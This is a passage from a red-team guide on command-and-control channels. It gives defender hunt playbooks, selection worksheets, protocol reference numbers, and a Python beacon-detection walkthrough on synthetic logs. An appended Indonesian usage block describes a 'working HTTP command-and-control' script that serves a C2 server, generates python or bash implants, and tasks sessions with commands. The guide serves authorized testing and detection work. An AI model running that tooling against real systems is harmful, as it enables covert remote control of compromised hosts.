channel family, the hunt a defender runs, the
evidence it needs, and the false-positive shape
that ends most hunts.
Operators read these as the final statement of
what their design will face.

### Playbook: HTTPS polling

Hunt:

1. Rank destinations by rarity for the fleet:
   first-seen in the window, few hosts, one
   process class.
2. For the top destinations, pull per-host
   connection intervals and run the timing
   descriptors: bounds, coefficient of
   variation, coverage of the day.
3. Join TLS fingerprints: the destination's
   client population should be varied; a single
   rare fingerprint is the channel's shape.
4. Inspect, where policy allows, the request
   shapes: uniform sizes, fixed paths, dressing
   strings around entropy.

Evidence needed: proxy or egress logs with
timestamps, TLS metadata, endpoint process
joins.
False-positive shape: software updaters and
telemetry agents — legitimate timers with rare
destinations.
The discriminator is the population and the
process: sanctioned updaters are known, signed,
and listed; the hunt's output is a process
nobody can name.

### Playbook: DNS channels

Hunt:

1. Rank registered domains by unique subdomains
   per host and by mean subdomain length.
2. Score the top domains' name entropy against
   the environment's legitimate machine-named
   services.
3. Check query-type mix and failure rates for
   the same domains.
4. Pull one host's full query stream under the
   suspect domain and read it: encoded data has
   no dictionary structure at all.

Evidence needed: resolver logs with full query
names — a resolver log that truncates names has
deleted the evidence, and the hunt's first
finding may be about the logging itself.
False-positive shape: DNS security products,
content-delivery naming, and mail authentication
checks, all catalogued in the environment's
baseline so the hunt starts above them.

### Playbook: Peer-to-peer meshes

Hunt:

1. Baseline workstation-to-workstation SMB:
   in most estates it is near zero outside
   administration tooling.
2. List named pipes per host from endpoint
   telemetry; diff against product baselines.
3. Correlate internal session rhythm with the
   one host whose external polling is already
   suspect: children inherit the parent's
   rhythm with a lag.

Evidence needed: endpoint telemetry with pipe
and process detail; internal network metadata.
False-positive shape: genuine administration —
remote management tools create the same shapes,
which is why the sanctioned-tool inventory is a
hunt input, and why exercises that use peer
channels test whether that inventory is current.

### Playbook: Cloud and SaaS channels

Hunt:

1. Rank identities by API-call rhythm: machine
   consumers poll; humans browse.
2. Look for identities whose calls touch exactly
   one queue, bucket, or workspace and nothing
   else, created recently, owned by no team.
3. Join the endpoint side: which process on
   which workload holds the identity's
   credentials, and is it in that workload's
   design?

Evidence needed: the provider's audit logs,
ingested — the hunt fails silently where the
pipeline drops data-access events, and the
exercise version of this hunt is how programmes
find that out.
False-positive shape: automation and backup
tooling, separated by ownership: every legitimate
identity has a team that answers for it.

### Playbook: Long-lived and interactive channels

Hunt:

1. Rank connections by duration per host class;
   read the top of the list — it is short
   enough to read, which is the analytic's
   virtue.
2. For WebSocket-shaped traffic, list upgrade
   handshakes by process and destination
   rarity.
3. Compare session times with the host's user
   activity: a two-hour session on a host whose
   user was absent is a story that needs an
   owner.

Evidence needed: connection metadata with
durations, proxy upgrade logs.
False-positive shape: collaboration and
streaming applications, separated by process
identity and destination population as before.

### The playbooks' common spine

Every playbook above is the same four moves:
rank by rarity, measure the rhythm, join the
process, demand an owner.
That is not a coincidence; it is what detection
of a well-built channel reduces to once content
is unavailable or unhelpful.
Programmes should teach the spine, staff the
joins — the data engineering that makes process
and owner answerable in minutes — and treat the
per-family details as variations.
Exercises, in turn, should be designed to test
the spine, not to exploit the one family whose
playbook the client has not written yet.

## Deep dive: Selection worksheets

Two worksheets close the deep dives: the
instruments a design review fills in, in the
open, before approving a channel or a framework.
They are reproduced here in full so an exercise
can adopt them without paraphrase drift.

### Worksheet A: Channel selection

Complete one per candidate channel.
A candidate with an empty row is not yet a
candidate.

| Field | Entry required |
|---|---|
| Channel family and transport | Named from the taxonomy |
| Exercise detection it tests | The sensor, analytic, or team, named |
| Initiation model | Polling, long polling, push, peer, rendezvous |
| Exchange shape | Combined, separate upload, staged |
| Sleep, jitter value and model | With the derivation from the stop conditions |
| Aggregate rate at full deployment | Computed, against the exercise limit |
| Throughput, upstream and downstream | Computed, with assumptions stated |
| Single block that ends it | Named, with the designed response |
| Fallback, if any | Separately approved, or "none" |
| Third parties touched | Each named, with agreement or accepted dependency |
| Observability split | Per hop: content, metadata, name, existence, nothing |
| Ground-truth artefacts | Profile, markers, timings, identifiers — listed |
| Teardown units | Every asset the channel creates, with its closure method |
| Cost and quota meters | Each named, with its ceiling |

Scoring, where the review compares candidates:

- Detection value: does the channel exercise
  the capability the exercise exists to test?
- Ground-truth quality: can defenders
  reconstruct it completely?
- Containment: how completely do the approved
  controls bound it?
- Cost of failure: when — not if — it fails in
  the lab, how much design falls with it?

The worksheet's discipline is that preference
is recorded last: a channel the operators enjoy
using scores on the same four lines as every
other candidate.

### Worksheet B: Framework selection

Complete one per candidate framework, from lab
evidence gathered by the proposing team.

| Criterion | Evidence required |
|---|---|
| Audit logging | A lab operation's exported log, showing operator, task, target, time |
| Access control | The account model as configured: individual operators, authentication strength, revocation demonstrated |
| Stop capability | A timed stop test per agent class, from the lab record |
| Transport fit | The approved transports the framework serves cleanly, demonstrated per transport |
| Profile control | The profile artefacts the framework exposes, filed from a lab build |
| Maintenance | Current release state and documentation currency, checked and dated |
| Teardown | Server, agents, and credentials revoked in a lab closure, verified |
| Team fluency | The operators who will run it, and their lab hours on this version |

Two rules govern the worksheet's use:

- Evidence beats assertion in every cell.
  A cell that says "supported" without the lab
  artefact is an empty cell.
- The worksheet is re-run when the framework's
  version changes materially.
  A selection made against a version the team
  no longer runs is a historical document, and
  the review treats it as one.

### Filing the worksheets

Both worksheets join the build record.
Months later, when the report's findings are
argued over — why this channel, why this
framework, why these parameters — the worksheets
are the answer that does not depend on anyone's
memory of a meeting.
That is the property every artefact in this
skill has been built to have, and it is the
right note for the deep dives to end on: the
work is the record, and the record is the work.

## Deep dive: Quick reference — the whole book on two pages

A closing reference for the operator in the
window and the analyst on shift: the book's
load-bearing numbers and decisions, collected.

### Numbers that recur

| Quantity | Value or rule | Where derived |
|---|---|---|
| DNS name maximum | 255 octets on the wire | DNS chapter |
| DNS label maximum | 63 octets | DNS chapter |
| Base32 density | 5 bits per character | DNS chapter |
| Planned upstream per DNS query | Roughly 100 payload bytes | DNS chapter's worked arithmetic |
| EDNS safe UDP size | 1232 bytes avoids fragmentation | DNS chapter |
| Beacon interval recovery | Sleep = (min + max) / 2; jitter = (max - min) / (max + min) under uniform jitter | Timing chapter's worked recovery |
| SQS message maximum | 256 KiB | Cloud mechanics chapter |
| SQS visibility timeout | 30 seconds default; up to 12 hours | Cloud mechanics chapter |
| SQS long-poll maximum wait | 20 seconds | Cloud mechanics chapter |
| Azure Queue message maximum | 64 KB | Cloud mechanics chapter |
| Pub/Sub ack deadline range | 10 to 600 seconds | Cloud mechanics chapter |

### Decisions that recur

| Decision | The book's default |
|---|---|
| Transport approval | Named in the scope record, per transport, or it does not run |
| Redirector gate | Path plus method plus header, minimum; forward nothing else |
| Team-server exposure | Management on the access network only; never public |
| Certificate for a public face | Public ACME issuance; issuance treated as publication |
| Blocked by the exercise's defenders | A result; recorded, not routed around |
| Rotation | Pre-approved in writing or it does not happen mid-window |
| Staging | Named per payload; stager traffic filed as ground truth |
| Data return | Hash-based proof by default; content only by written requirement |
| Stop | Rehearsed, timed, and verified per agent before real tasking |
| Teardown | Verified per inventory line, with silence windows from real sleep values |

### The five sentences that summarize the method

Authorization precedes infrastructure, always,
in writing, with names.
Every asset is inventoried at creation or it is
a breach in waiting.
The profile is ground truth, and ground truth is
delivered, not discovered.
Detection is the product; the channel is only
the instrument.
Teardown is verified, never asserted — and what
cannot be verified is reported as open.

## Worked walkthrough

An authorized-lab, defence-side pass end to end: plant known
beacon-shaped traffic in synthetic logs, detect it with interval
analytics, and package the ground truth defenders need. No C2
framework is deployed, no implant runs, and no live infrastructure
is built -- the "beacon" is planted timestamps in tester-owned
data, which is exactly how a purple team validates a detection
before any exercise traffic exists.

> [!CAUTION]
> This walkthrough is detection validation on synthetic data.
> Building or operating real C2 infrastructure belongs only inside
> a recorded authorization naming systems, operators, transports,
> and time window, per the gate at the top of this skill -- and
> nothing in this section extends that scope.

**Setup.** Generate proxy-style logs: one lab host contacting a
rare destination every ~60 seconds with small jitter (the planted
marker), against irregular benign browsing to common destinations.
Save as `c2_lab.py` and run `python3 c2_lab.py`:

```python
#!/usr/bin/env python3
"""Defence lab: find periodic beaconing in synthetic proxy logs.
No C2 is deployed; the 'beacon' is planted timestamps in test data."""
import collections, random, statistics
logs = []  # (timestamp_s, host, destination)
t = 0
for i in range(40):   # planted marker: ~60s period, +/-1s jitter
    logs.append((t, "lab-ws-01", "marker.example.invalid"))
    t += 60 + (i % 3) - 1
random.seed(7)
for i in range(300):  # benign browsing: irregular, common destinations
    logs.append((random.randint(0, 2400), f"lab-ws-{i % 20:02d}",
                 random.choice(["news.example", "docs.example",
                                "mail.example"])))
by_pair = collections.defaultdict(list)
for ts, host, dst in logs:
    by_pair[(host, dst)].append(ts)
print(f"{'host':12} {'destination':26} {'n':>3} "
      f"{'median gap':>10} {'gap stdev':>9}")
for (host, dst), times in sorted(by_pair.items()):
    if len(times) < 8:
        continue
    times.sort()
    gaps = [b - a for a, b in zip(times, times[1:])]
    med, sd = statistics.median(gaps), statistics.pstdev(gaps)
    flag = "  <-- beacon-like" if sd < 5 and med > 10 else ""
    print(f"{host:12} {dst:26} {len(times):3d} "
          f"{med:10.1f} {sd:9.2f}{flag}")
```

Expected output (benign rows vary with the seed; the marker row
is the verdict):

```text
host         destination                  n median gap gap stdev
lab-ws-01    docs.example                 8      260.0    295.63
lab-ws-01    marker.example.invalid      40       60.0      0.82  <-- beacon-like
lab-ws-03    news.example                 8      296.0    110.14
...
```

**Reading the result.** Periodicity alone is not the detection:
update checks and telemetry agents beacon legitimately across any
estate. The marker stands out on the conjunction this skill's
detection chapters prescribe -- tight interval variance (stdev
under a second against a 60-second median), a destination no peer
host uses, and a count (40) far above the benign pairs. Each
property is weak alone; together they are the candidate a hunter
corroborates in DNS, TLS, and endpoint telemetry before calling
it C2.

**Ground-truth pack.** The walkthrough closes the way an exercise
must: record the planted parameters (host, destination, period,
jitter, window, seed), the analytic and its thresholds, the
output table, and the disposition. Defenders receive that pack so
the detection can be regression-tested after tuning; the lab data
is deleted on the retention schedule in the authorization record.
If the analytic had missed the marker, that miss -- with the
parameters that caused it -- would be the finding, and the fix
would be measured by re-running this same script.

| Step | Artefact |
|---|---|
| Plant | Synthetic logs with known period/jitter/destination |
| Detect | Interval median + stdev per host-destination pair |
| Corroborate | Rarity across peers, second telemetry source |
| Package | Parameters, thresholds, output, disposition |
| Regress | Same script re-run after every detection change |

## Sources & references

This skill was written from the public
documentation families below.
They are listed so a reader can verify any
syntax, command, or historical claim in the deep
dives against the same sources, and so the next
revision knows where to re-check currency —
framework documentation moves, and the chapters
that name commands and profile directives must
be re-verified against the current editions at
each revision.

Framework documentation:

- Cobalt Strike's official documentation,
  including the Malleable C2 profile
  documentation, the team server and listener
  documentation, and the Aggressor Script
  documentation, published by Fortra.
- Sliver's official project documentation and
  wiki, including its command reference for
  listeners, implant generation, operators, and
  transports, published by Bishop Fox.
- Mythic's official documentation, including
  the architecture overview and the mythic-cli
  management documentation, and the documented
  catalogues of its agents and C2 profiles.
- Havoc's official project documentation and
  wiki, including its team server profile
  format.
- Brute Ratel C4's public product material
  published by Dark Vortex; its full
  documentation is license-held and is cited
  here only at the level the public material
  supports.
- PoshC2's official project documentation.
- Empire's official project documentation,
  including the server, API, and Starkiller
  interface documentation.

Standards and protocol references:

- RFC 9110, HTTP Semantics.
- RFC 9112, HTTP/1.1.
- RFC 9113, HTTP/2.
- RFC 9114, HTTP/3.
- RFC 6455, The WebSocket Protocol.
- RFC 8484, DNS Queries over HTTPS.
- RFC 7858, Specification for DNS over
  Transport Layer Security.
- RFC 1034 and RFC 1035, the DNS concepts and
  implementation specifications, with RFC 2181
  clarifications and RFC 6891 for EDNS(0).
- RFC 4648, the base16, base32, and base64
  data encodings.
- RFC 8446, TLS version 1.3.
- RFC 6962, Certificate Transparency, and its
  successor work.
- RFC 8555, the ACME protocol.
- RFC 9000, QUIC.

Tool documentation:

- Apache HTTP Server documentation for
  mod_rewrite, mod_proxy, mod_setenvif, and the
  authorization modules.
- nginx documentation for location matching,
  the proxy module, and the map module.
- HAProxy's configuration manual.
- Terraform's documentation and the official
  provider documentation for the providers
  used in the examples, published by HashiCorp
  and the provider maintainers.
- certbot documentation, published by the
  Electronic Frontier Foundation, and the
  acme.sh project's documentation.
- WireGuard's official documentation and
  manual pages for wg and wg-quick.
- OpenSSH documentation for sshd_config and
  client configuration.
- Zeek's documentation and scripting reference.
- Suricata's user guide and rule documentation.
- The Sigma specification and rule repository
  documentation.
- dig and the BIND tools documentation.

Research and vendor publications:

- The JA3 method publication by Salesforce's
  researchers, 2017, and the JA3S extension.
- The JA4+ fingerprint family publication by
  FoxIO, 2023.
- RITA's project documentation and methodology
  publications by Active Countermeasures.
- MITRE ATT&CK, for the technique vocabulary —
  in particular the Command and Control tactic,
  including T1071 Application Layer Protocol
  and its sub-techniques, T1105 Ingress Tool
  Transfer, and T1102 Web Service — as the
  shared mapping for findings.
- FireEye's December 2020 disclosure of the
  SolarWinds supply-chain compromise, and
  Microsoft's published analyses of SUNBURST's
  behaviour and DNS channel.
- Contemporaneous 2018 reporting and platform
  statements on Google's App Engine changes and
  Amazon CloudFront's changes that ended domain
  fronting on those platforms, and the public
  writing of the Signal and Tor projects on the
  same changes and their consequences for the
  meek transport.
- Google Cloud's 2022 Cobalt Strike detection
  and hunting publication, and the published
  team-server enumeration research of multiple
  security firms.
- Microsoft's published accounts of its
  Strontium domain-seizure actions.

A note on editions.
Where a claim in this skill depends on a
version — a framework's jitter model, a
provider's message limit, a platform's
fronting behaviour — the claim belongs to the
edition current when the chapter was written,
and the build record for any real exercise
must re-verify it against the edition actually
deployed.
Documentation is the authority; this skill is
the map to it.

Verified locators for the primary entries above:

- MITRE ATT&CK, Command and Control tactic (T1071, T1102,
  T1105 and peers): https://attack.mitre.org/tactics/TA0011/
- IETF RFC 9110, HTTP Semantics:
  https://www.rfc-editor.org/rfc/rfc9110
- IETF RFC 9112, HTTP/1.1: https://www.rfc-editor.org/rfc/rfc9112
- IETF RFC 9113, HTTP/2: https://www.rfc-editor.org/rfc/rfc9113
- IETF RFC 9114, HTTP/3: https://www.rfc-editor.org/rfc/rfc9114
- IETF RFC 6455, The WebSocket Protocol:
  https://www.rfc-editor.org/rfc/rfc6455
- IETF RFC 8484, DNS Queries over HTTPS:
  https://www.rfc-editor.org/rfc/rfc8484
- IETF RFC 7858, DNS over Transport Layer Security:
  https://www.rfc-editor.org/rfc/rfc7858
- IETF RFC 8446, TLS 1.3: https://www.rfc-editor.org/rfc/rfc8446
- IETF RFC 6962, Certificate Transparency:
  https://www.rfc-editor.org/rfc/rfc6962
- IETF RFC 8555, ACME: https://www.rfc-editor.org/rfc/rfc8555
- IETF RFC 9000, QUIC: https://www.rfc-editor.org/rfc/rfc9000
- Sliver (Bishop Fox): https://github.com/BishopFox/sliver
- Mythic: https://github.com/its-a-feature/Mythic
- Havoc: https://github.com/HavocFramework/Havoc
- Apache HTTP Server documentation (mod_rewrite, mod_proxy):
  https://httpd.apache.org/docs/current/
- nginx documentation: https://nginx.org/en/docs/
- HAProxy documentation: https://www.haproxy.org/#docs
- Terraform documentation: https://developer.hashicorp.com/terraform/docs
- Zeek documentation: https://docs.zeek.org/
- Suricata user guide: https://docs.suricata.io/
- SigmaHQ Sigma: https://github.com/SigmaHQ/sigma
- RITA (Active Countermeasures): https://github.com/activecm/rita

## Self-check

Before closing the work, confirm each item:

- [ ] Authorization named the operation, targets, operators,
      transports, and time window before any build.
- [ ] Every asset was inventoried at creation.
- [ ] A channel diagram exists and matches the build.
- [ ] The team server was never exposed directly to the target side.
- [ ] Redirectors forward only the designed profile and log locally.
- [ ] Operator access is individual, authenticated, and logged.
- [ ] The agent stop instruction was tested before real tasking.
- [ ] Every agent maps to a named in-scope target.
- [ ] Operations stayed inside approved rates and windows.
- [ ] Any out-of-scope contact was logged, not tasked, and reported.
- [ ] Ground truth was delivered to defenders as agreed.
- [ ] The report follows Evidence -> Finding -> Path.
- [ ] Teardown closed the inventory: agents removed, credentials
      revoked, servers stopped, domains and records accounted for.
- [ ] Defence notes name concrete detection and egress fixes.

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

offensive-c2 - working HTTP command-and-control.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/c2_infrastructure.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py c2-infrastructure --help
```

Sinopsis: `usage: c2_infrastructure [-h] [--serve] [--gen {,python,bash}] [--c2 C2] [--out OUT] [--task SID CMD] [--port PORT] [--bind BIND] [--key KEY] [--token TOKEN]`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py c2-infrastructure --serve
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py c2-infrastructure --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--serve` | — |
| `--gen {,python,bash}` | — |
| `--c2 C2` | — |
| `--out OUT` | — |
| `--port PORT` | — |
| `--bind BIND` | — |
| `--key KEY` | — |
| `--token TOKEN` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
